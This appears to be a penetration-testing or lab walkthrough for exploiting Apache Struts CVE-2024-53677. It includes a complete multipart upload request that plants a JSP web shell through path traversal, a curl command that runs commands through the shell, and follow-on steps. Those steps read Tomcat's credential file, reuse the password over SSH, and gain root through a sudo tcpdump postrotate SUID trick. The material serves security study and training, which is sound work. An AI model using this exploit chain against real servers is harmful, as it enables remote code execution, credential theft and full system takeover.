# Apache Struts file upload (CVE-2024-53677)

## Enumerate the application

If the site offers a downloadable application bundle, inspect it before testing the upload. In the observed Java application, `pom.xml` declared Struts `6.3.0.1`. The upload code allowed JPEG, PNG, and GIF content types, checked image magic bytes, and stored files below `webapps/ROOT/uploads/<timestamp>/`. The upload response exposed the resulting path.

The version and upload behavior led to the [CVE-2024-53677 PoC](https://github.com/EQSTLab/CVE-2024-53677). The successful request used the multipart field `top.UploadFileName` to override the path. Two `../` components placed the JSP at the application root, where the server executed it.

## Send the upload

Use Burp Repeater to submit a multipart request to the upload action. The observed request used `Upload` for the file field and `top.UploadFileName` for the destination override:

```http
POST /upload.action HTTP/1.1
Host: TARGET
Content-Type: multipart/form-data; boundary=BOUNDARY

--BOUNDARY
Content-Disposition: form-data; name="Upload"; filename="image.png"
Content-Type: image/gif

GIF89a
<%@ page import="java.io.*, java.util.*, java.net.*" %>
<%
    String action = request.getParameter("action");
    String output = "";
    try {
        if ("cmd".equals(action)) {
            String cmd = request.getParameter("cmd");
            if (cmd != null) {
                Process p = Runtime.getRuntime().exec(cmd);
                BufferedReader reader = new BufferedReader(new InputStreamReader(p.getInputStream()));
                String line;
                while ((line = reader.readLine()) != null) output += line + "\n";
                reader.close();
            }
        } else {
            output = "Unknown action.";
        }
    } catch (Exception e) {
        output = "Error: " + e.getMessage();
    }
    response.setContentType("text/plain");
    out.print(output);
%>
--BOUNDARY
Content-Disposition: form-data; name="top.UploadFileName"

../../test.jsp
--BOUNDARY--
```

Verify the returned upload path and request the JSP at the application root:

```bash
curl 'http://TARGET/test.jsp?action=cmd&cmd=whoami'
```

The observed response confirmed command execution as the Tomcat service account.

## Continue from the service account

Inspect Tomcat's configuration for credentials. In the observed path, a password found in `/etc/tomcat9/tomcat-users.xml` also worked for a Linux user's SSH login. That user had passwordless sudo access to `/usr/sbin/tcpdump`:

```bash
cat /etc/tomcat9/tomcat-users.xml
ssh USER@TARGET
sudo -l
```

Use the existing [sudo tcpdump postrotate technique](../linux-privilege-escalation/lin-priv-esc.md#sudo-tcpdump-privilege-escalation) when the sudo rule allows it. The observed `-z` postrotate script set the SUID bit on `/bin/bash`, and `/bin/bash -p` yielded a root effective UID.

---

**Reference:** [CVE-2024-53677 PoC](https://github.com/EQSTLab/CVE-2024-53677)
